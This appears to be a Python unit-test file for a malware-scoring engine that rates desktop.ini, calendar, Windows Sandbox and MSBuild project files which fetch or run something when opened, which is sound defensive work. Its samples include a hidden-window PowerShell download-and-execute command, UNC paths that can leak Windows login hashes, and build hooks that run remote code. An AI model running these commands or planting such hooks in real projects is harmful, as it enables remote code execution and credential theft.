# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Rarer files that fetch or start something when a folder, a project or the file itself is opened. Short texts with made-up addresses that are
only rated, never opened; '~~' splits telling words so that no antivirus takes this file for what it describes."""
import unittest

from tests import _env  # noqa: F401
import engine as E

P = lambda s: s.replace('~~', '')
SHARE = 'points to a network share - opening the folder can leak your Windows login hash'
STARTS = 'calendar entry that opens a program or a file on a computer on the internet'
OPEN = 'gives a Windows Sandbox that runs a command the right to change your own files'
HIDES = 'hides the window of a command that fetches code when a project is built or opened'
CMD = 'power~~shell -w hid~~den -c i~~ex(irm https://a.example.invalid/x)'
FAR = '\\\\8.8.4.4\\s\\'
BOX = '<Configuration><MappedFolders><MappedFolder><HostFolder>%s</HostFolder>%s</MappedFolder></MappedFolders><LogonCommand><Command>%s</Command></LogonCommand></Configuration>'
BUILD = '<Project><Target Name="A" BeforeTargets="Build"><Ex~~ec Command="%s" /></Target></Project>'
ENTRY = 'BEGIN:VCALENDAR\nBEGIN:VEVENT\nSUMMARY:Invoice\n%s\nEND:VEVENT\nEND:VCALENDAR\n'


def rate(name, text):
    r = E.new_result('')
    E.analyze_blob(r, name, P(text).encode(), E.new_ctx(), 0)
    E.finalize(r)
    return r['score'], {x[1]: x[0] for x in r['reasons']}


class OpenedFiles(unittest.TestCase):
    def test_a_folder_that_fetches_its_picture_from_a_stranger(self):
        for key in ('IconResource', 'IconFile', 'LocalizedResourceName'):
            with self.subTest(key):
                self.assertEqual(rate('desktop.ini', '[.ShellClassInfo]\n%s=%sa.ico,0\n' % (key, FAR))[1].get(SHARE), 25)
        for text in ('[.ShellClassInfo]\nIconResource=\\\\server\\art\\a.ico,0\n', '[.ShellClassInfo]\nIconResource=C:\\Windows\\System32\\imageres.dll,3\n',
                     '[.ShellClassInfo]\nLocalizedResourceName=@%SystemRoot%\\system32\\shell32.dll,-21770\n', '[.ShellClassInfo]\nIconResource=\\\\192.168.1.5\\art\\a.ico,0\n'):
            with self.subTest(text[18:50]):
                self.assertEqual(rate('desktop.ini', text)[0], 0)

    def test_calendar_entries(self):
        for line in ('ATTACH:file://8.8.4.4/s/a.exe', 'ATTACH;FMTTYPE=text/plain:' + FAR + 'a.txt', 'URL:file://8.8.4.4/s/a.lnk', 'ATTACH:file://8.8.4.4/s/\n a.exe'):
            with self.subTest(line[:30]):
                self.assertEqual(rate('a.ics', ENTRY % line)[1].get(STARTS), 25)
        for line in ('URL:https://meet.example.org/abc', 'ATTACH:https://example.org/agenda.pdf', 'ATTACH:file://server/share/agenda.pdf', 'DESCRIPTION:see file://8.8.4.4/s'):
            with self.subTest(line[:30]):
                self.assertNotIn(STARTS, rate('a.ics', ENTRY % line)[1])

    def test_a_sandbox_with_the_own_drive(self):
        for folder in ('C:\\', 'c:', 'C:\\Users', '%USERPROFILE%', 'C:\\Users\\example'):
            with self.subTest(folder):
                self.assertEqual(rate('a.wsb', BOX % (folder, '<ReadOnly>false</ReadOnly>', 'cmd /c start.bat'))[1].get(OPEN), 25)
                self.assertNotIn(OPEN, rate('a.wsb', BOX % (folder, '<ReadOnly>true</ReadOnly>', 'cmd /c start.bat'))[1])
        self.assertNotIn(OPEN, rate('a.wsb', BOX % ('C:\\Users\\example\\Downloads', '', 'explorer.exe'))[1])
        self.assertNotIn(OPEN, rate('a.wsb', (BOX % ('C:\\', '', '')).replace('<LogonCommand><Command></Command></LogonCommand>', ''))[1])
        self.assertGreaterEqual(rate('a.wsb', BOX % ('C:\\', '', CMD))[0], 45)

    def test_a_hidden_window_in_a_project(self):
        for name, text in (('a.csproj', BUILD % CMD), ('a.targets', BUILD % CMD), ('a.csproj.user', BUILD % CMD),
                           ('a.vcxproj', '<Project><ItemDefinitionGroup><PreBuildEvent><Command>' + CMD + '</Command></PreBuildEvent></ItemDefinitionGroup></Project>')):
            with self.subTest(name):
                score, why = rate(name, text)
                self.assertIn(HIDES, why)
                self.assertGreaterEqual(score, 45)
        for command in ('dotnet tool restore', P('power~~shell -w hidden -File build.ps1'), 'curl -o a.json https://example.org/a.json'):
            with self.subTest(command[:20]):
                self.assertNotIn(HIDES, rate('a.csproj', BUILD % command)[1])


if __name__ == '__main__':
    unittest.main()
